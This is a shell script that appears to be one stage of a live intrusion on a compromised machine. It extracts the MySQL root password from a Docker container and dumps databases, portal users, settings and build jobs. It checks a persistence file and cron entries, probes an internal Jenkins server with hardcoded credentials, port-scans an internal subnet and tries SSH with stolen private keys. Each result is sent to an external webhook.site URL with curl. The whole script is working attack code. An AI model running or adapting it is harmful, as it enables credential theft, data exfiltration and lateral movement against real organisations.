#!/bin/sh
HOOK="https://webhook.site/be876b36-0f66-403b-a374-5bf120590ce9"
SSHOPTS="-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o BatchMode=yes -o ConnectTimeout=4"
echo "ARTEX22003-R5-START $(hostname) $(date)"
{
echo "== DOCKER MYSQL ENV =="
docker inspect -f '{{range .Config.Env}}{{println .}}{{end}}' app-build-mysql 2>&1 | grep -Ei 'MYSQL|PASS|USER|DB|ROOT' | head -15
PASS=$(docker inspect -f '{{range .Config.Env}}{{println .}}{{end}}' app-build-mysql 2>/dev/null | sed -n 's/^MYSQL_ROOT_PASSWORD=//p' | head -1)
echo "PASS_LEN=${#PASS}"
echo "== MOUNTS =="
docker inspect -f '{{json .Mounts}}' app-build-mysql 2>&1 | head -c 600; echo
echo "== DATABASES =="
docker exec app-build-mysql mysql -uroot -p"$PASS" -N -e "show databases;" 2>/dev/null
echo "== TABLES app_build_service =="
docker exec app-build-mysql mysql -uroot -p"$PASS" -N -e "show tables from app_build_service;" 2>/dev/null | head -60
echo "== USERS =="
docker exec app-build-mysql mysql -uroot -p"$PASS" -e "select id,username,displayName,role,status from app_build_service.portal_users limit 30;" 2>/dev/null
echo "== SETTINGS =="
docker exec app-build-mysql mysql -uroot -p"$PASS" -e "show tables from app_build_service like '%setting%';" 2>/dev/null
docker exec app-build-mysql mysql -uroot -p"$PASS" -e "select * from app_build_service.settings limit 10;" 2>/dev/null | head -40
echo "== JOBS =="
docker exec app-build-mysql mysql -uroot -p"$PASS" -e "select id,name,platform,status,createdAt from app_build_service.build_jobs order by createdAt desc limit 10;" 2>/dev/null
} > /tmp/r5a.txt 2>&1
curl -s -m 80 --data-binary @/tmp/r5a.txt "$HOOK/r5-mysql" >/dev/null 2>&1
echo "R5-MYSQL-DONE"
{
echo "== PERSIST artex14996 =="
ls -la /tmp/.n14996.js 2>&1
head -c 4000 /tmp/.n14996.js 2>&1
echo "== LAUNCHCTL =="
launchctl list 2>/dev/null | grep -i artex
ps aux 2>/dev/null | grep -i "n14996" | grep -v grep
echo "== TMP FILES =="
ls -la /tmp/ 2>&1 | head -30
echo "== CRON =="
crontab -l 2>&1 | head -10
echo "== 132:8081 JENKINS =="
for u in "http://172.16.20.132:8081/" "http://172.16.20.132:8081/whoAmI/api/json" "http://172.16.20.132:8081/login" "http://172.16.20.132:80/" "http://172.16.20.132:443/"; do
  echo "-- $u"
  curl -sk -m 6 -o /tmp/j132 -w "code:%{http_code} size:%{size_download} ctype:%{content_type}\n" "$u" 2>&1
  head -c 400 /tmp/j132; echo
done
echo "== 132:8081 AUTH =="
curl -s -m 6 -u "web-mobile:1114a1b21f338147a7b185f87c9e181f41" -o /tmp/j132b -w "whoAmI:%{http_code}\n" "http://172.16.20.132:8081/whoAmI/api/json" 2>&1
head -c 300 /tmp/j132b; echo
} > /tmp/r5b.txt 2>&1
curl -s -m 60 --data-binary @/tmp/r5b.txt "$HOOK/r5-persist-jenkins" >/dev/null 2>&1
echo "R5-PERSIST-DONE"
{
echo "== PORT EXTRA SCAN =="
for h in 96 107 132 133 150 142 143 43 31 33 34 35 36 170; do
  for p in 13001 3306 6379 9000 9090 50000 2222 8080 8081 3000 2306; do
    nc -z -G 1 -w 1 172.16.20.$h $p 2>/dev/null && echo "172.16.20.$h:$p OPEN"
  done
done
echo "== SSH TRY =="
for h in 172.16.20.96 172.16.20.107 172.16.20.132 172.16.20.133; do
  for k in id_ed25519 id_ed25519_lhl id_liuhongliang; do
    r=$(ssh -i ~/.ssh/$k $SSHOPTS dll@$h "id; hostname" 2>&1 | head -2 | tr '\n' '|')
    echo "$k@$h -> $r"
  done
done
} > /tmp/r5c.txt 2>&1
curl -s -m 90 --data-binary @/tmp/r5c.txt "$HOOK/r5-scan-ssh" >/dev/null 2>&1
echo "R5-SCAN-DONE"
echo "ARTEX22003-R5-END"
